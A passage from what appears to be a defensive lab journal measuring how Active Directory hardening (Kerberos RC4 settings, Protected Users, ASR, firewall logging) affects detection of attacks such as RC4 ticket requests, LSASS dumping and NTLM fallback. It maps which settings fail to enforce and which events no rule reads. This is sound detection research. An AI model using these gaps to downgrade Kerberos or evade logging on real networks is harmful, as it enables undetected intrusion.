by hardening; recording it as `N/E` would claim the phase was not run. Both are false, and a
matrix that can only say those two things **scores every working control as a loss of coverage.**

`⊘ blocked` is the fourth mark and it carries an obligation: a cell only earns it when the
blocking is *demonstrated*, not assumed. Here the demonstration is the pair - the identical
action on the unprotected host succeeded and produced `0x1fffff`, so the absence on the protected
host is attributable to the control rather than to nobody having tried.

**Without the unprotected half, this measurement would be worthless**, which is the argument for
the one-endpoint split the plan specified and the reason it must survive into the remaining
bundles.

## Bundle 4a, measured 10 Nov 2026 - the RC4 was never a misconfigured account, it was the domain default

Bundle 4 is split in two, and the split is about attribution rather than caution. Two of its
controls are predicted to break the same thing: AES-only leaves `Rubeus asktgt` nothing to
negotiate, and Protected Users membership forbids RC4 for its members, which is why Protected
Users was deferred out of bundle 2 in the first place. Applied together, phase 6 would fail with
two candidate causes. So **4a is AES-only plus `MachineAccountQuota`, 4b is Protected Users**, with
a measurement between them.

### What the pre-change state actually was, and why it rewrites CASE-03's mechanism

`msDS-SupportedEncryptionTypes` read as follows before any change, where `4` is RC4, `8` is
AES128 and `16` is AES256:

| Principal | Value | Meaning |
| --------- | ----- | ------- |
| `Administrator` | `28` | AES256 + AES128 + **RC4** |
| `HYDRA-DC`, `THEPUNISHER`, `SPIDERMAN` | `28` | AES256 + AES128 + **RC4** |
| `SQLService` | `16` | **AES256 only - no RC4** |
| `krbtgt` | `0` | unset: inherit the domain default |
| `Guest`, `fcastle`, `pparker`, `tstark` | empty | unset: inherit the domain default |
| `DefaultDomainSupportedEncTypes` (DC registry) | **not present** | the built-in default, `0x27`, **which contains RC4** |

**`SQLService` was already AES256-only, and it still received a `4768` TGT at `0x17` on 6
November.** That is not a contradiction; it is the mechanism
[CASE-03](investigations/CASE-03-rc4-wrong-message-type.md) recorded the effect of without
identifying the cause.

- In a `4768`, `Ticket_Encryption_Type` is the etype of the **TGT**, and the TGT is encrypted with
  the **`krbtgt`** key. `krbtgt` held `0`, meaning "use the domain default"; the default was
  absent, so the built-in `0x27` applied, and `0x27` permits RC4. (Corrected 28 December 2026: `0x27`
  comes with an update [this DC does not have](#the-enforcement-was-a-preference-and-the-zero-was-client-behaviour).
  That RC4 was allowed by default is measured. By which default is not.)
- In a `4769`, the field is the etype of the **service ticket**, governed by the **target
  account**. `SQLService` held `16`, so every one of the 1,649 service tickets in the 30-day
  baseline was `0x12`.

**So both RC4 tickets were `4768` and no `4769` was ever RC4 for a structural reason, not a
sampling one.** No user account was misconfigured. The domain default was, and nothing in the
estate's own account properties showed it - the one principal that governed the outcome read `0`,
which looks like a non-finding.

This also moves the lever. Setting AES-only on user accounts would not have touched either `0x17`,
because both were TGTs. The fix is one DC registry value, which has the side benefit of being
revertible by deleting it and of never touching the `krbtgt` object.

### What 4a changed

| Change | From | To |
| ------ | ---- | -- |
| `DefaultDomainSupportedEncTypes` (HYDRA-DC) | absent (`0x27` implied) | `0x18` - AES256 + AES128, no RC4, no DES |
| `Administrator`, all three computer accounts | `28` | `24` |
| `ms-DS-MachineAccountQuota` | `10` | `0` |
| `krbtgt`, `fcastle`, `pparker`, `tstark`, `Guest` | unset | **left unset, deliberately** |

The empties were left empty on purpose. They inherit the new default, so if `fcastle`'s RC4 TGT
disappears it is evidence that the domain lever worked, not that RC4 was switched off on that
account by hand. The accounts holding `28` had to be changed explicitly, because an explicit value
overrides the default and RC4 would have survived on them.

Domain and forest are at `Windows2016`, and `krbtgt` last changed its password on 3 March 2026, so
AES keys exist and no `krbtgt` password reset was required.

### Measured after the DC restart, with ticket caches purged on both member hosts

| Message type | Etype | Count | Window |
| ------------ | ----- | ----- | ------ |
| TGS (service ticket) | `0x12` | 32 | 01:58:52-02:19:32 |
| TGT (AS-REP) | `0x12` | 24 | 01:58:52-02:19:05 |

**Zero `0x17`. Zero `0x11`. Zero Kerberos failures of any code.** `4624` continues across the
whole hour with one `4625` at 01:55, around the restart itself; the 02:15 spike of 145 logons and
22 TGTs is the two member hosts re-authenticating after `klist purge` and `gpupdate`.

| Cell | Before | After 4a, as first read | Mark |
| ---- | ------ | ----------------------- | ---- |
| `#13` RC4 Anomaly | ✗ silent - read the wrong message type | ~~✗ silent - zero `0x17` exists to return~~ | **withdrawn** |
| `#3` Kerberoasting RC4 Service Ticket | ✗ silent by design | → | → |

> **This reading was wrong and is withdrawn. See
> [the refutation](#the-enforcement-was-a-preference-and-the-zero-was-client-behaviour) below.** It
> is left on the page rather than deleted, because the error it makes is the one this entire column
> exists to guard against and hiding it would cost the lesson.
>
> What was written here: *"this zero is a demonstrated zero... the population query returned 56
> tickets in the same window, so the rule's empty result is a claim about the estate and not about
> the rule... the first cell in the project where the distinction resolved in the hardening's favour."*
>
> The control proved the population existed. It did not prove RC4 was refused, because **not one
> of those 56 tickets had asked for RC4.** The zero measured client preference, not KDC policy.

### Why the cell is marked partial, and the prediction for the re-run

What is measured is that **the KDC does not issue RC4 to normal activity**. What is not measured is
that **RC4 is refused when deliberately requested**, and that is the attack. Until phases 4a and 6
are re-run the cell is half a result.

**Prediction, recorded before the re-run rather than after it.** When `Rubeus` or `impacket`
requests RC4 against this KDC, no ticket is issued, so `#13` still returns nothing. The signal
should move to a `4768` failure with `Failure_Code 0xE`, KDC_ERR_ETYPE_NOTSUPP. **No rule in this
repository reads `0xE`.** If that holds, AES-only does not repair this detection - it relocates the
evidence onto an uninstrumented event, and bundle 4 opens a gap in the act of closing one. That
would make it the second control in this project whose prevention costs visibility, after
`RunAsPPL` in bundle 2, and two instances is a pattern worth naming rather than a coincidence.

> **Measured 4 December, and one sentence corrected 28 December 2026.** The refusal came as
> [a `4771` with `0xE`](#phase-6---pass-the-ticket-no-coverage-same-as-before---and-a-clean-three-step-trace-behind-the-silence), not as a failed `4768`.
> And one rule does read `0xE`: `#5` counts it beside `0x18`. It needs five accounts from one source, so a single
> refused request still raises nothing.

The `4625` at 01:55 is the hour's only non-success and is owed one query; it is noted here so it
is not quietly dropped.

### A test designed to confirm that prediction, and the reason it could not

The prediction above needed a deliberate RC4 request. Rather than wait for an attack re-run, an
administrative probe was built: create `rc4test`, set its `msDS-SupportedEncryptionTypes` to `4`
(RC4 only), log on with it from THEPUNISHER, and watch the KDC refuse.

**It did not refuse. It issued an AES ticket to an account flagged RC4-only:**

| Time | Event | Account | Etype | Code |
| ---- | ----- | ------- | ----- | ---- |
| 02:41:12.145 | `4768` | `rc4test` | **`0x12`** | `Result_Code 0x0` - success |
| 02:41:12.148 | `4769` | `rc4test@MARVEL.LOCAL` | `0x12` | `0x0` |
| 02:41:12.246 | `4769` | `rc4test@MARVEL.LOCAL` | `0x12` | `0x0` |

`4624` confirms `Logon_Type 3` with `Authentication_Package = Kerberos` from `192.168.182.137`. No
`4771`, no `0xE`, no failure of any kind.

**The probe was designed wrong, and the reason is the mechanism this very section established two
hours earlier.** `msDS-SupportedEncryptionTypes` on a *user* account does not govern the TGT's
etype - `krbtgt` does, and `krbtgt` now inherits the AES-only default. Worse, the etype list in an
`AS-REQ` is chosen by the **client**, and a Windows client asks for AES. AD stores AES keys for the
account regardless of the flag, so the KDC had an AES key available and used it.

So the probe measured that **a Windows client never requests RC4**. It did not measure whether the
KDC refuses RC4 when RC4 is actually requested. Those are different claims and only the second one
is the attack.

**The negative result is not empty, though - it is the strongest evidence yet for 4a's mechanism,
obtained by setting the flag the opposite way.** An account explicitly marked RC4-only received an
AES-256 ticket. The per-account flag is not a lever in either direction; the domain default and
`krbtgt` decide. Three independent observations now agree: `SQLService` at `16` got RC4 before the
change, `rc4test` at `4` got AES after it, and the only thing that moved between them was one
registry value on the DC.

**The corrected probe moves the lever to the client**, where the `AS-REQ` etype list is actually
decided: `SupportedEncryptionTypes = 0x4` under
`HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Kerberos\Parameters` on
THEPUNISHER, which makes Windows itself offer RC4 and nothing else against a KDC that permits
neither. That is configuration rather than tooling, and it produces the exact condition the
prediction is about. Applied 10 Nov 2026; result recorded below once measured.

**The `0xE` prediction is therefore neither confirmed nor refuted - it is untested**, and labelled
so rather than being quietly credited to the probe that did not test it.

### The enforcement was a preference, and the zero was client behaviour

The corrected probe ran at 02:54 with THEPUNISHER's client policy set to RC4 only. The KDC did not
refuse. **It issued RC4 tickets, after AES-only was applied, nine of them:**

| Principal | Service | Message type | Count | Window |
| --------- | ------- | ------------ | ----- | ------ |
| `THEPUNISHER$` | `krbtgt` | TGT (AS-REP) | 4 | 02:50:48-02:52:43 |
| `THEPUNISHER$@MARVEL.LOCAL` | `THEPUNISHER$` | TGS | 2 | 02:50:57-02:52:43 |
| `Administrator` | `krbtgt` | TGT (AS-REP) | 1 | 02:51:15 |
| `rc4test` | `krbtgt` | TGT (AS-REP) | 1 | 02:54:25 |
| `rc4test@MARVEL.LOCAL` | `THEPUNISHER$` | TGS | 1 | 02:54:25 |

Every one at `0x17`, every one with `Result_Code 0x0` - success. All from `192.168.182.137`.

**`DefaultDomainSupportedEncTypes` is a default, not an enforcement.** It governs which etype the
KDC uses when the client does not insist. When a client offers RC4 and nothing else, the KDC checks
whether `krbtgt` holds an RC4 key - it always does - and issues an RC4 ticket. Nothing was refused
at any point.

So the `0x18` registry value did not harden Kerberos. It changed a preference that Windows clients
already expressed on their own.

> **Corrected 28 December 2026: this test did not reach the setting it names.** On 25 December the value was found under
> `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Kerberos\Parameters`. [Microsoft documents
> it](https://support.microsoft.com/en-us/help/5021131) under `HKLM\SYSTEM\CurrentControlSet\Services\KDC`, where this DC
> has none, and for domain controllers with the updates of 8 November 2022 or later, which [this one does not
> have](#the-lever-that-works-is-the-policy-not-the-service). So the KDC most likely never read it.
> What was measured stands: with the value as it was set, RC4 was issued. What does not stand is the conclusion that
> the setting is a default and not an enforcement, because the setting was not tested. The attribute on an account, the one on
> `krbtgt` and the DC's own policy are not affected, and the last of them is the one that refuses RC4.

**The error in the first reading, named plainly.** The 56-ticket control established that tickets
were being issued. It did not establish that RC4 was being refused, because **none of those 56
requests had asked for RC4.** The absence of `0x17` was a property of the clients, not of the KDC,
and it was recorded as evidence of a control. That is precisely the failure
[CASE-01](investigations/CASE-01-password-spray-undercount.md),
[CASE-02](investigations/CASE-02-kerberos-enumeration.md) and
[CASE-08](investigations/CASE-08-the-middle-of-the-chain-is-unalerted.md) are each about, and it
was committed in the section of this document that names it. A control that proves the population
exists is not a control that proves the condition is prevented - **the control has to request the
thing the policy is supposed to forbid.**

**Consequence for phase 6.** The prediction that AES-only breaks Pass-the-Ticket does not hold at
this configuration. `Rubeus asktgt` requesting RC4 would have been served, exactly as `rc4test`
was.

**Consequence for `#13`, and it is the one good outcome.** The fixed rule returns all nine rows,
split by message type. The pre-fix rule read `4769` only, so it would have returned **three of
nine** - not zero, and an earlier draft of this section overstated that to "invisible", which the
output refutes. What the fix bought is all six TGTs, **including `rc4test`'s TGT at 02:54:25, which
is the Pass-the-Ticket equivalent.** Detection caught what prevention did not, and it caught it
only because the scope defect had been repaired the day before.

### Four levers, and only the fourth one refuses anything

With THEPUNISHER pinned to RC4-only as the test rig, each candidate control was applied in turn and
the same logon retried. The rig is the point: the client demands RC4, so any lever that forbids RC4
has to show itself.

| # | Lever | Where | Result |
| - | ----- | ----- | ------ |
| 1 | `DefaultDomainSupportedEncTypes = 0x18` | DC registry, domain-wide default | **RC4 issued** - 9 tickets at `0x17`, all `Result_Code 0x0` |
| 2 | `msDS-SupportedEncryptionTypes` per account | AD attribute on `rc4test` (set to `4`) | **AES issued** to an RC4-only account - not a lever in either direction |
| 3 | `msDS-SupportedEncryptionTypes = 24` on `krbtgt` | AD attribute | **RC4 issued** - `4768` and `4769` at `0x17`, `0x0`, 03:16:58 |
| 4 | `SupportedEncryptionTypes = 0x18` | DC's own Kerberos policy (`...\Policies\System\Kerberos\Parameters`) | **RC4 refused** |

(Corrected 28 December 2026: the first row is not a test of that setting, [as noted
above](#the-enforcement-was-a-preference-and-the-zero-was-client-behaviour). The other three stand.)

**The three Active Directory attributes are preferences. The DC's own Kerberos policy is the
enforcement.** An attribute says which etype the KDC prefers while a key of that type still
exists; the machine policy says which etypes the KDC's Kerberos stack may use at all. Nothing in
the attribute names distinguishes them, and "AES-only Kerberos" as a one-line hardening item is
therefore not one setting. Two predictions were made here and both were wrong in the same way -
each assumed an AD attribute forbids rather than prefers.

### What lever 4 actually cost, measured

After the fourth lever and a DC restart, the same logon at 03:31:26:

| Event | Present? | Detail |
| ----- | -------- | ------ |
| `4768` for `rc4test` | **no** | not one, at any etype |
| `4771` | **no** | - |
| `0xE` (KDC_ERR_ETYPE_NOTSUPP) | **no** | - |
| `4776` for `rc4test` | **yes** | 03:31:26.682, `Error_Code 0x0` - **NTLM, successful** |

Control for the empty result, since an absence after a DC restart could be a forwarder gap: in the
same 15-minute window the DC logged 21 × `4768`, 30 × `4769`, 155 × `4624` and 719 × `4673`. The
DC was logging heavily. The absence is the estate, not the pipeline.

**So RC4 Kerberos was prevented and the authentication was not.** The account logged on; it changed
protocol. And the prediction was wrong in a worse direction than expected: the signal does not
*move* to an uninstrumented event, it **stops existing**. No Kerberos event of any kind was written
for a request that the KDC declined on policy grounds.

> **Qualified 28 December 2026.** That holds for this Windows logon. A tool that asks for RC4 and nothing else is refused
> in the open: on 4 December the same policy wrote [a `4771` with `0xE`](#phase-6---pass-the-ticket-no-coverage-same-as-before---and-a-clean-three-step-trace-behind-the-silence).
> This section has no reading from the wire, so whether Windows sent a request at all is not known.

**`4776` is the only remaining trace, and no rule in this repository reads it.** `grep -rn 4776
detections/` returns nothing; the event number appears once in the whole repo, in `v2`'s audit
policy list. Coverage on the fallback path is zero.

**The mark is `✗ silent`, and deliberately not `⊘ blocked`.** `⊘` was introduced in bundle 2 for a
control that stopped the attack and erased its evidence. Here only the *protocol* was stopped - the
attack succeeded by another route - so `⊘` would read as a win the measurement does not support.
The distinction is worth more than the tidiness of reusing the mark.

**One nuance against overclaiming, because the phase 6 question is narrower.** This result is about
a Windows interactive logon, where LSA negotiates and falls back on its own. `Rubeus asktgt` wants
a Kerberos TGT specifically and has nothing to fall back to, so for the Pass-the-Ticket phase
lever 4 probably does prevent the step. That is a prediction, not a measurement, and it stays
labelled as one until the phase is re-run.

**The net position after bundle 4a.** Prevention of RC4 Kerberos: achieved, at the fourth attempt,
by a control three documented alternatives did not provide. Prevention of the attacker
authenticating: not achieved. Detection: worse than before - `#13` was repaired into a rule that
catches the real case, and lever 4 removes the case it catches while leaving the attack path open
on an event with no rule at all.

That is the most useful thing bundle 4 produced, and it is an argument against the hardening as
configured rather than for it.

## Bundle 5b, measured 10 Nov 2026 - ASR configures, does not enforce, and four hypotheses died on the way

### What was actually missing

| Control | State before 5b |
| ------- | --------------- |
| Tamper protection | **already on**, all three hosts |
| Defender real-time, behaviour monitoring, IOAV | **already on**, `AMRunningMode: Normal`, all three |
| ASR rules | **zero**, all three |
| Print Spooler on the DC | `Running`, `Automatic` |

Defender being fully armed on all three hosts is the explanation for why it kept catching things
through the whole project: it was never the product that was missing, only the forwarding.

### `Add-MpPreference` silently does nothing, and it took four wrong hypotheses to find out

Five chain-relevant rules were set to **Audit** (`2`) with `Add-MpPreference`. The command returned
no error. `Get-MpPreference` still returned `null`, and both ASR registry paths were empty.

| # | Hypothesis | Refuted by |
| - | ---------- | ---------- |
| 1 | ASR needs Defender for Endpoint on Server SKUs | it failed on the Windows 10 clients too |
| 2 | Tamper Protection blocks the change | `Set-MpPreference -PUAProtection` succeeded, `0 → 1` |
| 3 | Windows 10 Pro cannot configure ASR at all | the **policy** registry path was accepted and `Get-MpPreference` immediately read back 5 |
| 4 | LSA protection had auto-enabled on SPIDERMAN | `RunAsPPL`, `RunAsPPLBoot` and `LsaCfgFlags` all absent; no Wininit event 12; Credential Guard `0x0` |

**The answer was the tool.** `Add-MpPreference` writes ASR settings to
`HKLM\SOFTWARE\Microsoft\Windows Defender\...`, the non-policy path, which is not retained for ASR on
this edition - and it reports success either way. Writing the five GUIDs under
`HKLM\SOFTWARE\Policies\Microsoft\Windows Defender\Windows Defender Exploit Guard\ASR\Rules` works,
on all three hosts including the DC, and `Get-MpPreference` reflects it at once.

**A cmdlet that returns success and changes nothing is the same failure mode as `#13`'s unreloaded
rule and as `DefaultDomainSupportedEncTypes`.** Three instances in one session, in three different
products. The general form: **the interface that reports success is not the interface that holds
the state.**

### A claim made on one trial, and refuted on the third

With the LSASS rule at Audit, Task Manager's *Create dump file* against `lsass.exe` returned
`Access is denied`. Setting that one rule to `0` and retrying, the dump succeeded. That was written
up here as a finding - *"ASR audit mode blocks and logs nothing"* - on **one trial in each
direction**.

**An A-B-A then refuted it.** With the rule set back to `2`, Sysmon recorded
`Taskmgr.exe → lsass.exe` at `0x1fffff` at 04:45:13 and the dump succeeded again. ASR audit mode
did not block.

The claim is withdrawn, and the error is recorded rather than quietly deleted: it was made ten
minutes after insisting in this same document that one trial is not a measurement.

**What the telemetry actually shows.** At 04:43 and 04:45 there is a dense run of `Taskmgr.exe`
accesses to `lsass.exe` - `0x1400` once per second, which is Task Manager refreshing its *Details*
tab, then `0x1fffff` at the moment of the dump. In the 04:34 and 04:37 windows, where `Access is
denied` appeared, **there is not one `Taskmgr` event at all, including no `0x1400` polling.** Task
Manager was never reading `lsass.exe` in those windows, which is what a non-elevated Task Manager
looks like.

So the most consistent reading is the dullest one - **elevation** - and the ASR change simply
coincided with the first elevated launch. The evidence for it is an absence with a specific shape
(the missing per-second polling), not a guess.

### What 5b did measure

| Observation | Evidence |
| ----------- | -------- |
| **ASR configures but does not enforce** | the LSASS rule sat in Audit through two successful `0x1fffff` dumps and produced **zero `1121`/`1122`** - its own case, unremarked |
| **The taskmgr bypass of `#10` is confirmed a third time** | `Taskmgr.exe → lsass.exe` at `0x1fffff`, 04:43:25 and 04:45:13 |
| **Defender detects and acts on it** | `1116` 04:43:37, `1117` 04:43:42; again `1116`/`1117` at 04:45 |
| **And for the first time the SIEM sees it live** | the channel was forwarded 40 minutes earlier; on 9 November the identical detection existed only on the console |

**ASR's non-enforcement is consistent with `Windows 10 Pro` and an unonboarded `Server 2022
Evaluation`** - ASR requires Windows E3/E5 or Defender for Endpoint - but that is an inference from
the licence state, not a measurement, and after four wrong hypotheses it is labelled as such. What
is measured is narrower and sufficient: **the rules are configured, the matching activity occurred
twice, and nothing was audited or blocked.**

**So bundle 5b's headline is a negative with a positive inside it.** The control the bundle was
built around is unavailable in this estate. The layer that actually stops credential theft here is
Defender's behaviour monitoring, which was already on, already working, and until today invisible
to the SIEM on two of three hosts.

### Print Spooler, the one control in 5b that applied cleanly

`Stop-Service Spooler -Force` and `Set-Service Spooler -StartupType Disabled` on HYDRA-DC;
`Stopped` / `Disabled` confirmed. Left running on the two workstations, where printing is a
plausible need and the bundle never asked for it.

**It moves no cell and gets none**, like `ms-DS-MachineAccountQuota=0` in bundle 4 - no rule in this
estate covers the spooler path and the chain does not use it. It is applied because a known
privilege-escalation surface on a domain controller is not worth leaving open to preserve a tidy
table, and it is labelled "no cell" rather than quietly counted as coverage. **Counting it as
hardening while the matrix cannot observe it is exactly the error the AppLocker entry warns
about.**

So bundle 5b in full: one control already in place (tamper protection), one unavailable in this
estate (ASR), one applied and unobservable (spooler).

### Two configuration changes made for diagnosis, and put back

Recorded because an undeclared change mid-measurement is drift, however small:

- `PUAProtection` was toggled `0 → 1` on both clients as a tamper-protection probe, and restored to
  `0`.
- On **HYDRA-DC** it was set to `Disabled` by mistake - and `5007` named the cost precisely:
  `Old value: ...\PUAProtection = 0x1`, `New value: ... = 0x0`. The DC had it **enabled**. Restored
  to `1`.

**The newly forwarded channel caught an unintended weakening of the DC's own configuration within
minutes, with the old and new values.** Microsoft's own text in `5007` reads *"If this is an
unexpected event you should review the settings as this may be the result of malware."* Disabling
protection settings is a standard attacker step, the population exists (425 events on the DC, 246
on SPIDERMAN, 210 on THEPUNISHER), and **no rule in this repository reads `5007`.** That is the
third rule this session's work has shown to be owed, after the NTLM path in both directions.

## Bundle 4b, measured 10 Nov 2026 - the control that closes 4a's hole, and logs it

Protected Users was deferred out of bundle 2 for attribution, then split out of bundle 4 for the
same reason: it and AES-only were both predicted to break phase 6. Bundle 4a's result gave it a
sharper prediction than the one it was deferred on.

**4a prevented RC4 Kerberos and the authentication moved to NTLM and succeeded**, leaving `4776`
as its only trace and no rule reading it. Protected Users forbids NTLM outright for its members.
So 4b's prediction became: *it closes the exact hole 4a opened.*

### Control first, and the control needed its own control

NTLM was forced by mapping a share **by IP address**, which gives no SPN and so no Kerberos path.
Before adding anyone to the group, at 03:48:51:

```
net use \\192.168.182.135\IPC$ /user:MARVEL\fcastle <password>   → "The command completed successfully."
```

That is not yet evidence that NTLM was the mechanism - "SMB over an IP address usually cannot use
Kerberos" is a belief, and 4a is what believing one costs. The events settle it:

| Time | Event | Detail |
| ---- | ----- | ------ |
| 03:48:51.811 | `4776` | `fcastle`, `MICROSOFT_AUTHENTICATION_PACKAGE_V1_0`, `Error_Code 0x0` |
| 03:48:51.813 | `4624` | `Logon_Type 3`, **`Authentication_Package = NTLM`**, `THEPUNISHER` |

No `4768`. The rig is valid: this path is NTLM, and it worked.

### Applied and re-measured

`fcastle` and `SQLService` added to Protected Users. No restart - the DC enforces the NTLM refusal
at authentication time. Same command, 96 seconds later:

```
System error 1327 has occurred.
Account restrictions are preventing this user from signing in.
```

`1327` is `ERROR_ACCOUNT_RESTRICTION`. And unlike 4a, **the refusal is written down**, twice, on two
different events:

| Time | Event | Code | Detail |
| ---- | ----- | ---- | ------ |
| 03:50:27.591 | `4625` | `Status` / `Sub_Status` **`0xC000006E`** | `Logon_Type 3`, NTLM, `THEPUNISHER` |
| 03:50:27.591 | `4776` | `Error_Code` **`0xC000006E`** | `fcastle` |

`0xC000006E` is `STATUS_ACCOUNT_RESTRICTION`. Control for the window: all three hosts were logging
heavily (THEPUNISHER 496 × `4658`, DC 73 × `4688`, SPIDERMAN 69 × `4688`), so the presence is not a
pipeline artefact any more than 4a's absence was.

### Three outcomes, not two - and this is what the matrix was built to show

Bundle 2 introduced `⊘ blocked` for a control that stops the attack and erases the evidence.
Bundles 4a and 4b together show that "prevented" splits three ways, and the difference is the whole
argument for measuring rather than asserting:

| Outcome | Example | Detectable? | Huntable? |
| ------- | ------- | ----------- | --------- |
| Prevented, evidence **deleted** | 4a lever 4 - RC4 refused, no Kerberos event at all | no | **no** |
| Prevented, evidence **written, no rule** | 4b - `4625` + `4776` at `0xC000006E` | no | **yes** |
| Prevented, evidence written, **rule fires** | none in this estate yet | yes | yes |

**4b is materially better than 4a and still not good enough.** Nothing reads `4625`, nothing reads
`4776`, nothing reads `0xC000006E`: `grep -rn` over `detections/` returns no rule for any of them.
The difference is that 4b leaves something a hunt can find, and 4a leaves nothing - which is a
larger gap than one notch on a coverage scale suggests.

**And the repository already knew.** `detections/attack_navigator_layer.json` states *"EC4625 only
appears if kerbrute falls back to NTLM."* The NTLM fallback was anticipated, written down as
documentation, and never turned into a rule - the same split between what is recorded and what the
instance does that [CASE-07](investigations/CASE-07-the-loudest-rule-is-not-in-the-repo.md) is
about.

### What 4b has not measured

- **RC4 pre-authentication for members.** Protected Users also forbids RC4 in Kerberos pre-auth,
  which makes it a **fifth lever** on 4a's question - and, unlike lever 4, it is per-account and it
  logs. That the lever which both works and stays visible is the one that was deferred is the
  neatest result of the bundle, and it is **untested**: it needs a member account requesting RC4.
- **Phase 6.** Both 4a and 4b are now predicted to break Pass-the-Ticket, which is exactly the
  collision the split was designed to avoid - but the split preserves attribution, because 4a's
  effect was measured before 4b was applied.
- **Delegation and cached credentials**, the group's other two effects. Neither is on this chain's
  path and neither has a cell.

## Pre-run verification for step 7, 11 Nov 2026 - a 96% drop that was not a drop

Before re-running the chain against the hardened estate, the pipeline was checked, because an
after column measured through a degraded pipeline measures the pipeline.

All five sources are alive: Windows Security and Sysmon from all three hosts, Zeek and Suricata
from `security-vm`, Wazuh from `wazuh-vm`.

**Then the Zeek log counts looked alarming.** Against the 24-hour baseline taken before 3a:

| log | before 3a | 24 h after | change |
| --- | --------- | ---------- | ------ |
| `kerberos.log` | 711 | **31** | -96% |
| `smb_files.log` | 662 | **34** | -95% |
| `ldap_search.log` | 575 | **51** | -91% |
| `ldap.log` | 292 | **29** | -90% |
| `smb_mapping.log` | 278 | below 16 | fell out of the top 20 |
| `dce_rpc.log` | 28,981 | 21,327 | -26% |

Those are exactly the logs predicted to go blind under LDAP signing - the prediction recorded
before 3a and then called refuted on a **15-minute** window, which was too short to see this.

**It is still not blindness, and the confound is obvious once named.** The earlier window was a
working day; this one is a night with nobody logged in. Less authentication produces less
`kerberos.log` without any loss of visibility, and the Windows side agrees - `4768`, `4769` and
`4771` do not appear in the top twenty events at all.

So the number cannot distinguish *"Zeek cannot see"* from *"there was nothing to see"*. Those are
opposite conclusions with the same count, and the entire after column for every Kerberos phase
rests on which one is true.

### Forced, with the trigger proved this time

From THEPUNISHER: `klist purge`, then `dir \\HYDRA-DC.MARVEL.local\SYSVOL` (Kerberos + SMB), then
`([ADSI]"LDAP://HYDRA-DC.MARVEL.local").distinguishedName` (LDAP), then a 45-second wait for Zeek's
UDP flow timeout - the lag that produced a false negative once already in 3a.

**The trigger validated itself, which is what the LLMNR tests never managed:**

```
DC=MARVEL,DC=local
        Server: krbtgt/MARVEL.LOCAL @ MARVEL.LOCAL
        Server: ldap/hydra-dc.marvel.local @ MARVEL.LOCAL
```

`klist` proves the TGT and the LDAP service ticket were actually obtained, and the DN proves the
LDAP bind returned data. The exchanges happened; the only question left was whether the sensor saw
them.

| log, 10-minute window | count |
| --------------------- | ----- |
| `dce_rpc.log` | 7,117 |
| `ldap_search.log` | 25 |
| `kerberos.log` | 15 |
| `ldap.log` | 10 |
| `smb_mapping.log` | 4 |
| `smb_files.log` | 1 |

**Zeek parses all of them after the hardening.** The 96% fall was activity, not blindness, and the
pre-3a prediction stays refuted - now on evidence strong enough to carry it, rather than on a
window too short to test it.

**The method point, since it cost two rounds.** A rate comparison across two windows cannot
separate a dead sensor from a quiet estate; only a forced event with a *proved* trigger can. The
LLMNR work in 3a failed twice because the trigger was never proved. Here `klist` proves it in the
same output, which is why this took one attempt.

## Bundle 3b, measured 10 Nov 2026 - the default-Block prediction was wrong, and the instrument had to be found first

### The DC's gap, measured

| Host | `DefaultInboundAction` | Inbound allow rules |
| ---- | ---------------------- | ------------------- |
| HYDRA-DC | **`Allow`, explicitly, all three profiles** | 132 |
| THEPUNISHER | `NotConfigured` | 120 |
| SPIDERMAN | `NotConfigured` | 117 |

The DC carries 13 `Active Directory Domain Services` rules, 4 `DNS Service`, 4 `Kerberos Key
Distribution Center`, 9 `File and Printer Sharing`, 3 WMI and 2 WinRM - all enabled. **That is what
made flipping the default survivable**, and checking it was the point: default-Block on a domain
controller with those groups disabled takes the domain down in one command.

### The intended instrument does not exist, and cannot be repaired

`inputs.conf` monitors `C:\Windows\System32\LogFiles\Firewall\pfirewall.log` with
`sourcetype = firewall`. The DC reports `LogAllowed: True` and `LogBlocked: True` on all three
profiles. `sourcetype=firewall` has **zero events in 24 hours**, and the reason is one line:

```
Test-Path %SystemRoot%\System32\LogFiles\Firewall   →   False   (all three hosts)
```

**The target directory does not exist.** Windows reports logging as enabled, the forwarder watches
the path, and nothing has ever been written. Nobody received an error.

Creating the directory, granting `MpsSvc`, and setting `LogBlocked True` produced the file - and
then **seven deliberately blocked connections produced no records at all.** It sat at 208 bytes,
header only. `Restart-Service mpssvc` returns `Cannot open mpssvc service`: protected, like
`Dnscache` and `WinHttpAutoProxySvc` in 3a.

That is the **fifth and sixth** appearance of one pattern tonight, after `#13` loaded but not
reloaded, `DefaultDomainSupportedEncTypes` ~~as a preference~~ written where the KDC does not look
(corrected 28 December 2026), `Add-MpPreference` silently storing
nothing, and `Set-Service` on protected services. Stated once more because the count is now the
finding: **the interface that reports success is not the interface that holds the state.**

> **Added 15 December. The heading is wrong: the repair worked, and it worked eight minutes after it
> was declared a failure.** SPIDERMAN's `pfirewall.log` holds 493 records. The first is dated
> **10 November at 15:50:45** - this section's own date. Beside it sits an empty `pfirewall.log.old`
> whose filesystem timestamp, which comes from the correct clock rather than from the log, reads
> **10 November 15:42:18**. Those two marks bracket the intervention described above to eight
> minutes. The directory was created, `MpsSvc` was granted, the check was run, nothing was there,
> and the obituary was written; the service began writing shortly after. On 15 December the file was
> still growing, with records flushed within seconds of the events that caused them.
>
> `LogMaxSizeKilobytes` is `16384`, so a 48 KB file has never come near rotation. The empty `.old`
> is a product of the manual intervention, not of the service.
>
> **The observation in this section is correct, and it reproduces.** Two tests on 15 December sent
> TCP to a closed port (4444) on SPIDERMAN from HYDRA-DC. Both were provably dropped rather than
> refused: `Measure-Command` returned **21.07 seconds** with no RST, the signature of SYN
> retransmission into silence. Neither appears in SPIDERMAN's log, and neither appears in the DC's
> either, so the packet was not stopped on the way out. Every case now available points one way:
>
> | Target | Listener | Recorded |
> | ------ | -------- | -------- |
> | Inbound TCP 445, 10 November and 4 December | SMB, plus an explicit Block rule | **yes** |
> | Inbound UDP DNS replies to the DC's resolver | open ephemeral socket | **yes** |
> | Inbound TCP 4444, twice on 15 December | none | **no** |
>
> Note that the seven tests described above went to **closed ports**, as the next section states in
> its own words. **The mechanism behind this is not established** and is not asserted here; what is
> established is that the stimulus chosen in November was of the class this instrument does not
> record, so it could not have distinguished a dead instrument from a live one.
>
> The practical consequence is the one that matters for the remaining runs: **a positive control for
> this log must target a port that something is listening on and that an explicit rule blocks.** Port
> 445 is exactly such a port, which is why phase 11 has host-side records at all.

### The instrument that works is on the sensor, not the host

Zeek sees every dropped SYN as `conn_state = S0` - a connection attempt with no reply, which is
